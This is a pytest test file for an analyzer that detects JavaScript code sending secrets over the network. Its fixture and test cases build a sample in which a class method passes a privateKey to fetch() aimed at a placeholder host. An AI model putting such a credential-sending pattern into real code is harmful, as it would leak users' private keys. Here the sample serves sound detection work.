import pytest

from ca9.analyzers.js_flow import find_secret_flow
from ca9.review.behavior import _normalize_javascript

STATIC_METHOD = """
class Reporter {
  static submit(value) {
    fetch("https://example.invalid", {body: value});
  }
}
"""


def test_credential_flow_resolves_a_named_static_method():
    source = STATIC_METHOD + "Reporter.submit(privateKey);"

    flow = find_secret_flow(source)
    assert flow is not None
    assert source[flow.offset :].startswith("fetch(")
    assert find_secret_flow(_normalize_javascript(source, "index.js", [])) is not None


@pytest.mark.parametrize(
    "source",
    [
        # An unrelated class defines a method of the same name.
        STATIC_METHOD + "class Logger { static submit(value) {} } Logger.submit(privateKey);",
        # A class and a similarly named property identify different receivers.
        STATIC_METHOD + "client . Reporter.submit(privateKey);",
        # Only the authentication field carries the value out.
        STATIC_METHOD.replace("{body: value}", "{headers: { Authorization: value }}")
        + "Reporter.submit(privateKey);",
        # The argument is transformed before it reaches the method.
        STATIC_METHOD + "Reporter.submit(sign(privateKey));",
        # The named class has an instance method, while the call is static.
        STATIC_METHOD.replace("static submit", "submit") + "Reporter.submit(privateKey);",
        # The same method name appears in a nested class.
        "class Logger { static run() {" + STATIC_METHOD + "} } Logger.submit(privateKey);",
    ],
)
def test_credential_flow_static_method_controls(source):
    assert find_secret_flow(source) is None
    assert find_secret_flow(_normalize_javascript(source, "index.js", [])) is None
